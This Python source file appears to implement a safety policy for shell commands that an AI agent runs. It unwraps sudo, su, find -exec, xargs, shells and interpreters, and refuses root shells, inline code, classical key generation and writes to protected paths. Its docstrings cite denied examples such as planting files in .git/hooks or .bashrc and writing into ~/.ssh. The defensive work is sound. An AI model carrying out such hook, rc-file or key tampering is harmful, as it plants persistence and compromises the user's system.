#: ``-y`` public key, ``-p`` passphrase, ``-s`` certificate, ``-Y`` signature, ``-K``
#: download from a FIDO key, ``-M screen``). ``-A`` generates, whatever else is given.
_SSH_KEYGEN_MODES = frozenset("BDFHKLMQRYceiklprsy")
#: ssh-keygen's classical key types, named in a refusal; any other non-post-quantum value is
#: "a type that is not post-quantum", so the detail never repeats the model's text.
_SSH_CLASSICAL_KEY_TYPES = frozenset({"rsa", "dsa", "ecdsa", "ecdsa-sk", "ed25519", "ed25519-sk"})
#: The ssh names among ``_pq.PQ_KEY_EXCHANGE_GROUPS`` (lower case; the rest are TLS names),
#: which a ``KexAlgorithms=-pattern`` list must not remove.
_SSH_PQ_KEX = tuple(sorted(name for name in PQ_KEY_EXCHANGE_GROUPS if name == name.lower()))
#: openssl commands that generate a classical key whatever their options say.
_OPENSSL_KEYGEN = {"genrsa": "RSA", "gendsa": "DSA"}
#: Options of every openssl command below that take a value.
_OPENSSL_PROVIDER_VALUES = frozenset(
    {"engine", "propquery", "provider", "provider-path", "provparam", "rand", "writerand"}
)
#: openssl commands that may generate a classical key or parameters, and their options that
#: take a value, from ``openssl <command> -help`` (OpenSSL 3.0 and 4.1, no option a value in
#: one and a flag in the other). Any other option is read as a flag (``req -sha256``,
#: ``genpkey -aes256``), so a word after it is read where an option could be.
_OPENSSL_VALUE_OPTIONS: dict[str, frozenset[str]] = {
    "genpkey": _OPENSSL_PROVIDER_VALUES
    | {"algorithm", "config", "encopt", "out", "outform", "outpubkey", "paramfile", "pass"}
    | {"pkeyopt"},
    "req": _OPENSSL_PROVIDER_VALUES
    | {"CA", "CAkey", "addext", "cipher", "config", "copy_extensions", "days", "extensions"}
    | {"in", "inform", "key", "keyform", "keygen_engine", "keyout", "nameopt", "newkey"}
    | {"not_after", "not_before", "out", "outform", "passin", "passout", "pkeyopt", "reqexts"}
    | {"reqopt", "section", "set_serial", "sigopt", "subj", "vfyopt"},
    "ecparam": _OPENSSL_PROVIDER_VALUES
    | {"conv_form", "in", "inform", "name", "out", "outform", "param_enc"},
    "dsaparam": _OPENSSL_PROVIDER_VALUES | {"in", "inform", "out", "outform"},
    "dhparam": _OPENSSL_PROVIDER_VALUES | {"in", "inform", "out", "outform"},
}


@dataclass(frozen=True)
class _Write:
    """A redirection that writes: its operator, target and the command's program, and
    (1.2.1, for a read) where in the line it sits (:class:`_Segment`). ``writer`` (1.3.2):
    a path a program writes to in its own arguments (:data:`_WRITERS`), read as a file and
    as a directory; ``operator`` is then the option that names it, or the program.
    ``joined``, ``dots`` and ``base``: a source's name inside such a destination, as
    :class:`_Destination` has them. ``elsewhere``: the command runs in a directory the line
    does not give (``find -execdir``), so a relative target is held. ``directory``: a
    writer's path is also read as a directory it may fill (``_Destination.directory``)."""

    operator: str
    target: str
    program: str
    at: tuple[int, ...] | None = None
    writer: bool = False
    joined: bool = False
    elsewhere: bool = False
    dots: bool = False
    base: str = ""
    directory: bool = True


def _undecided(target: str) -> bool:
    """Whether the shell decides ``target`` when it runs: a ``$`` value, a glob, a brace
    expansion, or a tilde form other than ``~/...`` (``~root/x``, ``~+``)."""
    if any(char in _UNDECIDED_TARGET for char in target):
        return True
    return target.startswith("~") and target != "~" and not target.startswith("~/")


def _normalized_target(target: str) -> str:
    """``target`` with ``.`` and ``..`` resolved (``/tmp/../dev/sda`` is ``/dev/sda``) and
    a leading ``//`` read as ``/``, as Linux reads it."""
    path = posixpath.normpath(target)
    return "/" + path.lstrip("/") if path.startswith("//") else path


@functools.lru_cache(maxsize=16)
def _glob_cuts(deny: tuple[str, ...]) -> tuple[tuple[str, str, str], ...]:
    """Each ``deny`` glob cut at every ``/`` once a part before it holds a character other
    than ``*`` and ``?`` (``*/.git/hooks/*`` at ``*/.git`` and ``*/.git/hooks``,
    ``.git/modules/*/config`` at ``.git/modules/*`` too; ``*/...`` is never cut at its
    leading ``*``, which would name every directory), and an absolute glob at ``/`` itself,
    as ``(cut, case-folded; the rest of the glob; the glob)``."""
    cuts: list[tuple[str, str, str]] = []
    for glob in deny:
        parts = glob.split("/")
        if glob.startswith("/"):
            cuts.append(("/", glob[1:], glob))
        named = False
        for index, part in enumerate(parts[:-1]):
            named = named or bool(set(part) - {"*", "?"})
            if named:
                cut = "/".join(parts[: index + 1])
                cuts.append((cut.casefold(), glob[len(cut) :], glob))
    return tuple(cuts)


def _admits_directory(directory: str, allow: tuple[str, ...]) -> bool:
    """Whether a ``redirect_allow`` glob admits every path beneath ``directory``: it ends in
    ``*`` (which crosses ``/``) and matches ``directory/`` itself (``.claude/*`` admits
    ``.claude``; ``.git/hooks/?`` admits no directory)."""
    return any(
        admitted.endswith("*") and fnmatch.fnmatchcase(directory.rstrip("/") + "/", admitted)
        for admitted in allow
    )


def _directory_glob(target: str, deny: tuple[str, ...], allow: tuple[str, ...]) -> str | None:
    """The ``deny`` glob a writer's destination meets read as a directory (1.3.2): one cut at
    a ``/`` (:func:`_glob_cuts`) matches ``target`` whatever the case
    (:func:`_write_forms`), unless an ``allow`` glob admits every path beneath it
    (:func:`_admits_directory`). So ``mv payload sub/.git`` meets ``*/.git/config`` and
    ``tar -C ~/.ssh`` meets ``~/.ssh/*``; ``target`` is normalized
    (:func:`_normalized_target`)."""
    forms = _write_forms(target)
    for cut, _rest, glob in _glob_cuts(deny):
        if any(fnmatch.fnmatchcase(form, cut) for form in forms):
            return None if _admits_directory(target, allow) else glob
    return None


def _write_forms(target: str) -> tuple[str, ...]:
    """``target`` as a case-insensitive file system may read it (1.3.2): lower-cased (as
    1.3.1 matched it) and case-folded after NFC (``.baſhrc`` is ``.bashrc`` on APFS, the
    Kelvin sign a ``k``), so matching either only adds refusals."""
    return tuple(dict.fromkeys((target.lower(), unicodedata.normalize("NFC", target).casefold())))


class _WritePlaces:
    """What the redirect check reads once per line (1.3.2): the directories a relative
    target may sit in (:func:`_working_directories`, worked out on first use) and whether
    the line's globs match a leading dot (:func:`_dot_globbing`)."""

    def __init__(self, walk: _Walk) -> None:
        self._walk = walk
        self._directories: _Directories | None = None
        self.dots = _dot_globbing(walk)

    @property
    def directories(self) -> _Directories:
        if self._directories is None:
            self._directories = _working_directories(self._walk)
        return self._directories


def _write_texts(write: _Write, walk: _Walk) -> tuple[list[str], bool]:
    """The texts a write target may have once the shell has run (1.3.2), and whether the
    shell still decides it: each value the line gives put in (:func:`_with_values`), each
    brace expansion made, a glob kept as a pattern. A source's name inside a destination
    is undecided only where its value is not known (``cp "$f" out/`` in no ``for``
    loop); any other target the shell decides stays undecided, as before 1.3.2, after its
    known forms are read (``D=.git/hooks; cp x $D/pre-commit`` is denied, and so is
    ``cp x $HOME/.bashrc``, ``$HOME`` read as a home)."""
    target = write.target
    if _INPUT_TARGET in target:
        return [], True
    texts = [target]
    unknown = not write.joined and _undecided(target)
    if "$" in target:
        given = _with_values(target, walk.values, walk.arrays)
        texts = [text for text in given or () if "$" not in text]
        unknown = unknown or given is None or not texts or _unknown_value(target, walk, write.at)
        homed = _HOME_VARIABLE.sub("~", target, count=1)
        if "$" not in homed:
            texts.append(homed)  # `$HOME/.bashrc`, as the read check reads it
    made: list[str] = []
    for text in texts:
        expansions = _brace_expansions(text) if "{" in text else [text]
        if expansions is None:
            unknown = True
        else:
            made += expansions
    return list(dict.fromkeys(made)), unknown


def _write_paths(target: str) -> list[str]:
    """A write target as ``redirect_deny`` matches it (1.3.2): normalized
    (:func:`_normalized_target`), and as the read check reads a path (:func:`_read_path`:
    a home written out is ``~``, ``/private/etc`` is ``/etc``, ``~/../..`` climbs from a
    home two levels below ``/``, and one that climbs out of a home also from ``/root``). A
    relative path that climbs above the line's directory is read from a home too
    (``../.bashrc``), and from ``/`` when it climbs three levels or more, as deep as a
    project in a home directory sits: a line run one or two levels below ``/`` (``/app``)
    that climbs to ``/`` is not read so (``cp x ../lib/y`` stays a write beside the
    project)."""
    paths = [_normalized_target(target), _read_path(target)]
    homed = _HOME_VARIABLE.sub("~", target, count=1)
    if homed.startswith("~/") and _normalized_target(homed[2:]).startswith(".."):
        paths.append(_read_path("/root/" + homed[2:]))  # `~/../etc/x` as root
    climbed = _climbed(target)
    if climbed:
        paths.append(_read_path("~/" + climbed))
        if _normalized_target(target).startswith("../../.."):
            paths.append(_read_path("/" + climbed))
    return list(dict.fromkeys(paths))


def _actions(argv: list[str]) -> frozenset[str]:
    """The :data:`_ACTION_OPTIONS` of ``argv``'s program that its words carry."""
    options = _ACTION_OPTIONS.get(_program(argv[0])) if argv else None
    return frozenset(word for word in argv[1:] if word in options) if options else frozenset()


# -------------------------------------------------------------------------------- options


def _words(text: str) -> tuple[str, ...]:
    """A list of option names, written as one line."""
    return tuple(text.split())


def _skip_options(
    args: list[str], with_value: Iterable[str], flags: Iterable[str], *, numbers: bool = False
) -> int:
    """The index of the first argument after the leading options and their values.

    An option outside ``with_value`` and ``flags`` is refused: a parser that guessed at it
    could take the program a wrapper runs for an option's value. ``numbers`` reads ``-10``
    as an option (``nice -10``).
    """
    takes_value, known = set(with_value), set(flags) | set(with_value)
    index = 0
    while index < len(args):
        arg = args[index]
        if arg == "--":
            return index + 1
        if numbers and _is_number_option(arg):
            index += 1
            continue
        if not arg.startswith("-") or arg == "-":
            return index
        name = arg.split("=", 1)[0] if arg.startswith("--") else arg[:2]
        if name not in known:
            raise _Unanalyzable(f"it passes {name}, an option the policy does not know")
        attached = "=" in arg if arg.startswith("--") else len(arg) > 2
        index += 2 if name in takes_value and not attached else 1
    return index


def _is_number_option(arg: str) -> bool:
    return len(arg) > 1 and arg[1:].isdigit()  # `nice -10`, read as its own option


# ------------------------------------------------------------------------------- wrappers

Inner = list[str] | str  # an argv, or a line a shell will run
_Wrapper = Any  # Callable[[list[str]], list[Inner]]


def _rest(argv: list[str], start: int) -> list[Inner]:
    rest = argv[start:]
    return [rest] if rest else []


def _env(argv: list[str]) -> list[Inner]:
    args = argv[1:]
    index = 0
    while index < len(args):
        arg = args[index]
        name = arg.split("=", 1)[0] if arg.startswith("--") else arg[:2]
        if arg == "--":
            index += 1
            break
        if name in ("-S", "--split-string"):
            value, used = _option_value(args, index)
            return [shlex.split(value) + args[index + used :]]
        if not arg.startswith("-") or _is_assignment(arg):
            break
        if name in ("-u", "--unset", "-C", "--chdir"):
            index += _option_value(args, index)[1]
        elif arg in ("-", "-i", "--ignore-environment", "-0", "--null", "-v", "--debug"):
            index += 1
        else:
            raise _Unanalyzable(f"it passes {name}, an option the policy does not know")
    # NAME=value words stay, for the walk to refuse or follow; with no command after
    # them env prints its environment and is the command judged.
    rest = args[index:]
    # whether a command follows; the walk refuses a dangerous assignment when it walks it,
    # and with nothing after the assignments it is refused here, as before 1.2.1
    if _command_words(rest, lenient=True):
        return [rest]
    _command_words(rest)
    return []


def _option_value(args: list[str], index: int) -> tuple[str, int]:
    arg = args[index]
    if "=" in arg and arg.startswith("--"):
        return arg.split("=", 1)[1], 1
    if not arg.startswith("--") and len(arg) > 2:
        return arg[2:], 1
    if index + 1 >= len(args):
        raise _Unanalyzable(f"{arg} has no value")
    return args[index + 1], 2


def _simple(
    with_value: tuple[str, ...],
    flags: tuple[str, ...],
    positional: int = 0,
    *,
    numbers: bool = False,
) -> Any:
    """A wrapper whose options come first and whose command follows ``positional`` words."""

    def unwrap(argv: list[str]) -> list[Inner]:
        start = 1 + _skip_options(argv[1:], with_value, flags, numbers=numbers) + positional
        return _rest(argv, start)

    return unwrap


def _xargs(argv: list[str]) -> list[Inner]:
    start = 1 + _skip_options(
        argv[1:],
        with_value=_words(
            "-a --arg-file -d --delimiter -E -I --replace -L --max-lines -n --max-args -P "
            "--max-procs -s --max-chars --process-slot-var --eof"
        ),
        flags=_words(
            "-0 --null -o --open-tty -p --interactive -r --no-run-if-empty -t --verbose -x --exit "
            "--show-limits -e -i -l"
        ),
    )
    return _rest(argv, start) or [["echo"]]  # xargs with no command runs echo


def _xargs_beside(argv: list[str]) -> list[Inner]:
    """The command xargs runs as its own option table reads it (1.2.1), where that differs
    from :func:`_xargs`'s reading, which stays: walked beside it, so no verdict drops."""
    start = _xargs_replace(argv)[1]
    rest = argv[start:]
    old = _xargs(argv)
    return [rest] if rest and (not old or old[0] != rest) else []


_FIND_ACTIONS = ("-exec", "-execdir", "-ok", "-okdir")
#: find's primaries that take a value (GNU findutils 4.10 and BSD find), and ``-fprintf``,
#: which takes two; ``-newerXY`` takes one too (:func:`_find_values`).
_FIND_VALUE_TESTS = frozenset(
    _words(
        "-name -iname -path -ipath -wholename -iwholename -regex -iregex -lname -ilname "
        "-newer -anewer -cnewer -Bnewer -perm -type -xtype -user -group -uid -gid -size "
        "-links -inum -atime -ctime -mtime -Btime -amin -cmin -mmin -Bmin -used -fstype "
        "-maxdepth -mindepth -samefile -context -printf -fprint -fprint0 -fls -regextype "
        "-files0-from -flags -xattrname"
    )
)
_FIND_NEWER = re.compile(r"-newer[aBcmt][aBcmt]", re.ASCII)


def _find_values(word: str) -> int:
    """How many words after ``word`` find reads as its values (1.3.2)."""
    if word == "-fprintf":
        return 2
    return 1 if word in _FIND_VALUE_TESTS or _FIND_NEWER.fullmatch(word) else 0


def _exec_blocks(argv: list[str], real: bool) -> list[tuple[int, int]] | None:
    """Where each of find's ``-exec`` / ``-execdir`` / ``-ok`` / ``-okdir`` commands starts
    (the action word's index) and ends (its ``;`` or ``+``). The first reading ends one at
    the first ``;`` or ``+``; the ``real`` one (1.3.2) as find does, at a ``;`` or at a
    ``+`` right after ``{}``, so ``cp -f + .git/hooks/pre-commit ';'`` is one command, and
    past a test's value (``-name -exec`` names ``-exec``). None when a command has no end
    in that reading."""
    blocks: list[tuple[int, int]] = []
    index = 1
    while index < len(argv):
        if real and _find_values(argv[index]):
            index += 1 + _find_values(argv[index])
            continue
        if argv[index] in _FIND_ACTIONS:
            end = next(
                (
                    i
                    for i in range(index + 1, len(argv))
                    if argv[i] == ";"
                    or (argv[i] == "+" and (not real or (i > index + 1 and argv[i - 1] == "{}")))
                ),
                None,
            )
            if end is None:
                return None
            blocks.append((index, end))
            index = end
        index += 1
    return blocks


def _find(argv: list[str]) -> list[Inner]:
    """The commands find runs: as first read, and (1.3.2) beside them, where it differs,
    as find reads them (:func:`_exec_blocks`), so no verdict drops."""
    inner: list[Inner] = []
    index = 1
    while index < len(argv):
        if argv[index] in _FIND_ACTIONS:
            end = next((i for i in range(index + 1, len(argv)) if argv[i] in (";", "+")), None)
            if end is None:
                raise _Unanalyzable(f"its {argv[index]} has no closing ; or +")
            inner.append(argv[index + 1 : end])
            index = end
        index += 1
    for start, end in _exec_blocks(argv, real=True) or []:
        if argv[start + 1 : end] not in inner:
            inner.append(argv[start + 1 : end])
    return inner


_SHELL_LONG_FLAGS = frozenset(
    {"--login", "--norc", "--noprofile", "--posix", "--restricted", "--verbose", "--noediting"}
)


def _shell(argv: list[str]) -> list[Inner]:
    """``bash -c LINE`` runs LINE; ``bash script`` is the shell running a file: a leaf,
    which ``_Walk`` records with its file (:func:`_script_operand`) so the policy asks about
    or denies it (0.10.37); a shell with neither reads its program from stdin or a
    terminal: refused."""
    args = argv[1:]
    index = 0
    while index < len(args) and args[index].startswith(("-", "+")):
        arg = args[index]
        if arg == "--":
            index += 1
            break
        if arg.startswith("--"):
            if arg not in _SHELL_LONG_FLAGS:
                raise _Unanalyzable(f"it passes {arg}, an option the policy does not know")
        elif arg[0] == "-" and "c" in arg[1:]:
            if index + 1 >= len(args):
                raise _Unanalyzable(f"its {arg} has no command")
            # The shell may run another word (`sh -c -- LINE`): ShellCommandPolicy.decide
            # judges that one on its own (_shell_operand_line, 1.2.0), so its assignments
            # never reach this walk.
            return [args[index + 1]]
        elif arg[0] == "-" and ("s" in arg[1:] or "i" in arg[1:]):
            break  # -s and -i read the program from stdin or a terminal
        elif arg[1:] in ("o", "O"):
            index += 1  # -o / +o take an option name
        index += 1
    else:
        if index < len(args):
            return []  # a script file: the shell itself is the command judged
    if index < len(args) and args[index - 1] == "--":
        return []
    raise _Unanalyzable(f"{_program(argv[0])} reads its program from stdin or a terminal")


def _run_key(item: list[str]) -> tuple[str, ...]:
    """What a shell argv runs, for keeping one of each: its program, its options up to the
    ``-c`` cluster and the line after it. The words after the line are the shell's ``$0``,
    ``$1`` ..., read as su's own words on the outer line, so they are left out."""
    if not item or _wrapper(_program(item[0])) is not _shell:
        return tuple(item)  # `runuser -u USER CMD ...`: every word is the command
    args = item[1:]
    for index, arg in enumerate(args):
        if arg.startswith("-") and not arg.startswith("--") and "c" in arg[1:]:
            # through the operand the shell runs: the word after -c may be `--` or `-x`
            end = _shell_operand_index(args, index + 1 + _option_names(arg))
            return (item[0], *args[: end + 1])
    return tuple(item)


def _shell_operand_line(argv: list[str]) -> str | None:
    """The line a shell given ``argv`` runs when it is not the word after ``-c`` (1.2.0):
    the shell reads options and ``--`` after ``-c`` too and runs the first operand
    (``sh -c -- LINE``, ``sh -c -x LINE``), and each ``o`` / ``O`` in the cluster takes an
    option name first (``sh -co posix LINE``). None when it is that word, or no line."""
    args = argv[1:]
    index = 0
    while index < len(args) and args[index].startswith(("-", "+")):
        arg = args[index]
        if arg == "--" or (arg.startswith("--") and arg not in _SHELL_LONG_FLAGS):
            return None
        if arg[0] == "-" and not arg.startswith("--") and "c" in arg[1:]:
            operand = _shell_operand(args, index + 1 + _option_names(arg))
            try:
                walked = _shell(argv)
            except _Unanalyzable:
                walked = []
            return None if operand is None or operand in walked else operand
        if arg[0] == "-" and not arg.startswith("--") and ("s" in arg[1:] or "i" in arg[1:]):
            return None
        index += 1 + _option_names(arg)
    return None


def _option_names(arg: str) -> int:
    """How many option names a shell's short-option cluster takes: one per ``o`` / ``O``
    (``-eo pipefail``, ``-xco posix``); none for a long option."""
    return 0 if arg.startswith("--") else sum(arg[1:].count(letter) for letter in "oO")


def _shell_operand_index(args: list[str], index: int) -> int:
    """Where :func:`_shell_operand` finds the operand (``len(args)`` when there is none)."""
    while index < len(args):
        arg = args[index]
        if arg in ("--", "-"):
            return index + 1
        if not arg.startswith(("-", "+")) or arg == "+":
            return index
        index += 1 + _option_names(arg)
    return index


def _shell_operand(args: list[str], index: int) -> str | None:
    """The first operand a shell reads from ``args[index:]`` after its options: ``-o`` /
    ``+o`` take a name, ``--`` and a lone ``-`` end the options."""
    while index < len(args):
        arg = args[index]
        if arg in ("--", "-"):
            index += 1
            break
        if not arg.startswith(("-", "+")) or arg == "+":
            break
        index += 1 + _option_names(arg)
    return args[index] if index < len(args) else None


def _shell_takes_c(args: list[str]) -> bool:
    """Whether a shell given ``args`` reads ``-c`` among its leading options, before its
    first operand (``-s /bin/bash -c x`` hands ``-c`` on as an argument)."""
    index = 0
    while index < len(args):
        arg = args[index]
        if arg in ("--", "-", "+") or not arg.startswith(("-", "+")):
            return False
        if arg.startswith("--"):  # a long option the shell does not know stops it
            if arg not in _SHELL_LONG_FLAGS:
                return False
            index += 1
            continue
        if arg[0] == "-" and "c" in arg[1:]:
            return True
        index += 1 + _option_names(arg)
    return False


def _script_operand(argv: list[str]) -> str | None:
    """The script file a shell leaf runs (``sh FILE``, ``bash -x FILE``, ``bash -- FILE``),
    found as :func:`_shell` finds it."""
    args = argv[1:]
    index = 0
    while index < len(args):
        arg = args[index]
        if arg == "--":
            return args[index + 1] if index + 1 < len(args) else None
        if not arg.startswith(("-", "+")):
            return arg
        if arg[1:] in ("o", "O"):
            index += 1  # -o / +o take an option name
        index += 1
    return None


@dataclass(frozen=True)
class _Interpreter:
    """How one interpreter's command line names its program.

    ``inline`` letters (``python -c``, ``node -e``, ``perl -e``) run code nobody can check;
    ``module`` (``python -m mod``) runs ``mod``, judged as a command; ``values`` letters
    take a value; a first plain word is the script, and the interpreter running it is the
    command judged. With none of those it reads its program from stdin: refused.
    """

    inline: frozenset[str]
    values: frozenset[str] = frozenset()
    long_inline: frozenset[str] = frozenset()
    long_values: frozenset[str] = frozenset()
    module: str | None = None

    def __call__(self, argv: list[str]) -> list[Inner]:
        args = argv[1:]
        index = 0
        while index < len(args):
            arg = args[index]
            if arg == "-":
                break
            if arg == "--":
                if index + 1 < len(args):
                    return []
                break
            if not arg.startswith("-"):
                return []
            step, inner = self._option(args, index)
            if inner is not None:
                return inner
            index += step
        raise _Unanalyzable(f"{_program(argv[0])} reads its program from stdin")

    def _option(self, args: list[str], index: int) -> tuple[int, list[Inner] | None]:
        arg = args[index]
        if arg.startswith("--"):
            name = arg.split("=", 1)[0]
            if name in self.long_inline:
                raise _InlineCode(f"it runs inline code ({name})")
            return (2 if name in self.long_values and "=" not in arg else 1), None
        for position, letter in enumerate(arg[1:], start=1):
            if letter in self.inline:
                raise _InlineCode(f"it runs inline code (-{letter})")
            if letter == self.module:
                attached = arg[position + 1 :]
                module = attached or (args[index + 1] if index + 1 < len(args) else "")
                if not module:
                    raise _Unanalyzable(f"its -{letter} names no module")
                return 0, [[module, *args[index + (1 if attached else 2) :]]]
            if letter in self.values:
                return (1 if arg[position + 1 :] else 2), None
        return 1, None


_PYTHON = _Interpreter(
    frozenset("c"), frozenset("WX"), module="m", long_values=frozenset({"--check-hash-based-pycs"})
)
_NODE = _Interpreter(
    frozenset("ep"),
    frozenset("r"),
    frozenset({"--eval", "--print"}),
    frozenset(
        {"--require", "--import", "--loader", "--experimental-loader", "--input-type", "--title"}
    ),
)
_PERL = _Interpreter(frozenset("eEc"), frozenset("IMmxilF0CdD"))
_RUBY = _Interpreter(frozenset("e"), frozenset("IrCEFKTWx"))


def _sudo(argv: list[str]) -> list[Inner]:
    args = argv[1:]
    start = 1 + _skip_options(
        args,
        with_value=_words(
            "-C --close-from -D --chdir -g --group -h --host -p --prompt -R --chroot -r --role -t "
            "--type -T --command-timeout -U --other-user -u --user"
        ),
        flags=_words(
            "-A --askpass -b --background -B --bell -E --preserve-env -e --edit -H --set-home -i "
            "--login -K --remove-timestamp -k --reset-timestamp -l --list -n --non-interactive -P "
            "--preserve-groups -S --stdin -s --shell -V --version -v --validate"
        ),
    )
    inner = _rest(argv, start)
    if any(a in ("-i", "-s", "--login", "--shell") for a in args[: start - 1]):
        if not inner:
            raise _Unanalyzable("it opens a root shell")
        # sudo escapes the words for the shell it runs, and how differs between sudo
        # versions and sudo-rs (1.9 leaves `$` alone): a marker in them is refused.
        _refuse_substitution_in(argv[start:])
        return [shlex.join(argv[start:])]
    return inner


def _doas(argv: list[str]) -> list[Inner]:
    if "-s" in argv[1:]:
        raise _Unanalyzable("it opens a root shell")
    inner: list[Inner] = _simple(("-u", "-C"), ("-n", "-L"))(argv)
    return inner


def _chroot(argv: list[str]) -> list[Inner]:
    start = 1 + _skip_options(argv[1:], ("--userspec", "--groups"), ("--skip-chdir",))
    if start + 1 >= len(argv):
        raise _Unanalyzable("it opens a shell in the new root")
    return _rest(argv, start + 1)


def _watch(argv: list[str]) -> list[Inner]:
    args = argv[1:]
    start = 1 + _skip_options(
        args,
        with_value=("-n", "--interval", "-q", "--equexit"),
        flags=_words(
            "-b --beep -c --color -C --no-color -d --differences -e --errexit -g --chgexit -p "
            "--precise -t --no-title -w --no-wrap -x --exec -r --no-rerun"
        ),
    )
    if any(a in ("-x", "--exec") for a in args[: start - 1]):
        return _rest(argv, start)
    return [" ".join(argv[start:])] if argv[start:] else []  # run through `sh -c`


def _busybox(argv: list[str]) -> list[Inner]:
    return _rest(argv, 1)


#: su's and runuser's options (util-linux ``su-common.c``: ``getopt_long`` over
#: ``c:fg:G:lmpPs:ThVw:``, runuser adding ``u:``). GNU getopt reads them after the user
#: name too, takes an unambiguous prefix of a long name, and bundles short ones (``-lc``).
_SU_SHORT_VALUES = frozenset("cgGsw")
_SU_SHORT_FLAGS = frozenset("flmpPThV")
_SU_LONG = {
    "--command": "c",
    "--session-command": "c",
    "--group": "g",
    "--supp-group": "G",
    "--shell": "s",
    "--whitelist-environment": "w",
    "--fast": "f",
    "--login": "l",
    "--preserve-environment": "p",
    "--pty": "P",
    "--no-pty": "T",
    "--help": "h",
    "--version": "V",
}


def _su_long(name: str, longs: Mapping[str, str]) -> str | None:
    """The short letter a long option (or an unambiguous prefix of one) stands for."""
    if name in longs:
        return longs[name]
    letters = {letter for long, letter in longs.items() if long.startswith(name)}
    return letters.pop() if len(letters) == 1 else None


def _su_like(argv: list[str], *, runuser: bool) -> list[Inner]:
    """``su`` / ``runuser`` (1.2.0): the line ``-c``, ``--command`` and
    ``--session-command`` hand the target user's shell, as ``SHELL -c LINE``, and the
    shell arguments after the user name (``su root -- -c LINE``); ``runuser -u USER CMD``
    runs CMD as an argv. ``-s SHELL`` names the program that runs the line; with ``-m`` /
    ``-p`` and no ``-s`` it is ``$SHELL``, which the policy cannot see, so that line is
    refused, as is an ``-s`` program the shell decides or the policy does not know as a
    shell. su is read twice, with getopt's permutation and without it (``POSIXLY_CORRECT``
    stops at the user name, so ``su root -s -c LINE`` hands ``-s -c LINE`` to the shell),
    and a ``-`` is a login only as the first operand. Without a command su opens a shell
    and stays the command judged, as before: an option the reader does not know is refused
    only when a later word could be one that runs a line."""
    found: list[Inner] = []
    for permute in (True, False):
        try:
            items = _su_read(argv, runuser=runuser, permute=permute)
        except _Unanalyzable:
            if any(_su_may_run_line(word) for word in argv[1:]):
                raise
            items = []
        found += [item for item in items if item not in found]
    return found


def _su_may_run_line(word: str) -> bool:
    """Whether ``word`` could be su's ``-c`` (alone, bundled or attached) or a prefix of
    ``--command`` / ``--session-command``."""
    if word.startswith("--"):
        name = word.partition("=")[0]
        return len(name) > 2 and (
            "--command".startswith(name) or "--session-command".startswith(name)
        )
    return word.startswith("-") and "c" in word[1:]


def _su_read(argv: list[str], *, runuser: bool, permute: bool) -> list[Inner]:
    """:func:`_su_like`'s reading, which raises on an option it does not know."""
    longs = dict(_SU_LONG, **({"--user": "u"} if runuser else {}))
    values = _SU_SHORT_VALUES | ({"u"} if runuser else set())
    commands: list[str] = []
    shell: str | None = None
    preserve = login = False
    user: str | None = None
    positional: list[str] = []
    args = argv[1:]
    index = 0
    while index < len(args):
        arg = args[index]
        index += 1
        if arg == "--":
            positional += args[index:]
            break
        if arg == "-" or not arg.startswith("-"):
            if not permute:  # POSIXLY_CORRECT: the options end at the first operand
                positional += args[index - 1 :]
                break
            positional.append(arg)
            continue
        options: list[tuple[str, str | None]] = []
        if arg.startswith("--"):
            name, equals, value = arg.partition("=")
            letter = _su_long(name, longs)
            if letter is None:
                raise _Unanalyzable(f"it passes {name}, an option the policy does not know")
            if letter in values and not equals:
                if index >= len(args):
                    raise _Unanalyzable(f"its {name} has no value")
                value, index = args[index], index + 1
            options.append((letter, value if letter in values else None))
        else:
            for position, letter in enumerate(arg[1:], start=1):
                if letter in values:
                    value = arg[position + 1 :]
                    if not value:
                        if index >= len(args):
                            raise _Unanalyzable(f"its -{letter} has no value")
                        value, index = args[index], index + 1
                    options.append((letter, value))
                    break
                if letter not in _SU_SHORT_FLAGS:
                    raise _Unanalyzable(f"it passes -{letter}, an option the policy does not know")
                options.append((letter, None))
        for letter, given in options:
            if letter == "c" and given is not None:
                commands.append(given)
            elif letter == "s":
                shell = given
            elif letter == "u":
                user = given
            preserve = preserve or letter in "mp"
            login = login or letter == "l"
    if positional and positional[0] == "-":  # util-linux: a login only as the first operand
        login, positional = True, positional[1:]
    if runuser and user is not None:
        if commands or shell is not None:
            raise _Unanalyzable("it mixes --user with a command or shell option")
        return [positional] if positional else []
    extra = positional[1:]  # after the user name: the shell's own arguments
    if permute:
        runs_line = bool(commands) or any(
            word.startswith("-") and not word.startswith("--") and "c" in word[1:] for word in extra
        )
    else:  # the options after the user reach the shell: a line only if it takes -c
        runs_line = bool(commands) or _shell_takes_c(extra)
    if not runs_line:
        return []
    if shell is None and preserve and not login:
        raise _Unanalyzable("it runs the line with the shell $SHELL names, which it cannot see")
    if shell is not None and (_shell_decides(shell) or _wrapper(_program(shell)) is None):
        raise _Unanalyzable("it runs the line with a program it does not know as a shell")
    if len(commands) > 1:
        raise _Unanalyzable("it passes more than one command")
    program = shell if shell is not None else "sh"  # the target user's login shell, as sh
    return [[program, "-c", commands[0], *extra] if commands else [program, *extra]]


_WRAPPERS: dict[str, _Wrapper] = {
    "env": _env,
    "xargs": _xargs,
    "find": _find,
    "sudo": _sudo,
    "doas": _doas,
    "nohup": _simple((), ()),
    "timeout": _simple(
        ("-k", "--kill-after", "-s", "--signal"),
        ("--preserve-status", "--foreground", "-v", "--verbose"),
        positional=1,
    ),
    "nice": _simple(("-n", "--adjustment"), (), numbers=True),
    "ionice": _simple(("-c", "--class", "-n", "--classdata"), ("-t", "--ignore")),
    "stdbuf": _simple(("-i", "--input", "-o", "--output", "-e", "--error"), ()),
    "setsid": _simple((), ("-c", "--ctty", "-f", "--fork", "-w", "--wait")),
    "chroot": _chroot,
    "watch": _watch,
    "busybox": _busybox,
    "node": _NODE,
    "nodejs": _NODE,
    "perl": _PERL,
    "ruby": _RUBY,
}


def _wrapper(program: str) -> _Wrapper | None:
    if program in _SHELLS:
        return _shell
    if program == "python" or (
        program.startswith("python") and program[6:].replace(".", "").isdigit()
    ):
        return _PYTHON
    return _WRAPPERS.get(program)


# ------------------------------------------------------------------------------------ git

_GIT_VALUE_OPTIONS = _words(
    "-C --git-dir --work-tree --namespace --super-prefix --list-cmds --attr-source"
)
_GIT_FLAGS = _words(
    "-p --paginate -P --no-pager --bare --no-replace-objects --literal-pathspecs "
    "--glob-pathspecs --noglob-pathspecs --icase-pathspecs --no-optional-locks --no-lazy-fetch "
    "--no-advice --version --help --html-path --man-path --info-path"
)
#: Variables that move the global config file git reads (``$HOME/.gitconfig``,
#: ``$XDG_CONFIG_HOME/git/config``): a file the policy never reads can rewrite where a
#: remote points, so ``git_remotes`` refuses a git command on a line that sets one (0.18.3).
